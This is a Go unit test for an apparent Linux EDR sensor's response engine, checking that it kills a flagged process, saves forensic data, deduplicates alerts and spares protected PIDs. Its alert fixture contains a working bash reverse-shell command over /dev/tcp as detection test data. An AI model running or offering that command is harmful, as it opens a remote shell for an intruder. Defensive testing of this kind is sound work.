package responder

import (
	"io"
	"log/slog"
	"os"
	"syscall"
	"testing"
	"time"

	"github.com/AlexChambless-SW/linux-edr-sensor/internal/collector"
	"github.com/AlexChambless-SW/linux-edr-sensor/internal/detector"
)

func TestResponderContainmentAndDeduplication(t *testing.T) {
	forensicDir := t.TempDir()
	logger := slog.New(slog.NewTextHandler(io.Discard, nil))
	eng := NewEngine(ModeKill, forensicDir, logger)

	var signaledPID int
	var sentSignal syscall.Signal
	eng.SignalFunc = func(pid int, sig syscall.Signal) error {
		signaledPID = pid
		sentSignal = sig
		return nil
	}

	alert := detector.Alert{
		ID:          "alert-9999-test",
		RuleID:      "EDR-002",
		RuleName:    "Reverse Shell Command Pattern Detected",
		MitreTactic: "Command and Control (T1059.004)",
		Severity:    detector.SeverityCritical,
		Process: &collector.ProcessEvent{
			PID:     9999,
			PPID:    100,
			Name:    "bash",
			Cmdline: "bash -i >& /dev/tcp/10.0.0.1/4444 0>&1",
		},
		DetectedAt: time.Now().UTC(),
	}

	// 1. First trigger should send SIGKILL and persist forensic JSON file
	rec, handled := eng.Handle(alert)
	if !handled {
		t.Fatal("expected first alert to be handled")
	}
	if signaledPID != 9999 || sentSignal != syscall.SIGKILL {
		t.Fatalf("expected SIGKILL to PID 9999, got sig=%v pid=%d", sentSignal, signaledPID)
	}
	if rec.ActionTaken != "TERMINATED_SIGKILL" {
		t.Fatalf("expected TERMINATED_SIGKILL, got %s", rec.ActionTaken)
	}
	if _, err := os.Stat(rec.ForensicSaved); err != nil {
		t.Fatalf("expected forensic file at %s: %v", rec.ForensicSaved, err)
	}

	// 2. Duplicate trigger for same (PID, RuleID) should be deduplicated
	if _, handledAgain := eng.Handle(alert); handledAgain {
		t.Fatal("expected duplicate alert for same PID and RuleID to be deduplicated")
	}

	// 3. Safety guard: must never signal PID 1 or current sensor PID
	selfAlert := alert
	selfAlert.ID = "alert-self-test"
	selfAlert.Process = &collector.ProcessEvent{PID: os.Getpid(), Name: "sensor"}
	selfRec, _ := eng.Handle(selfAlert)
	if selfRec.ActionTaken != "SKIPPED_PROTECTED_PID" {
		t.Fatalf("expected SKIPPED_PROTECTED_PID for self PID, got %s", selfRec.ActionTaken)
	}
}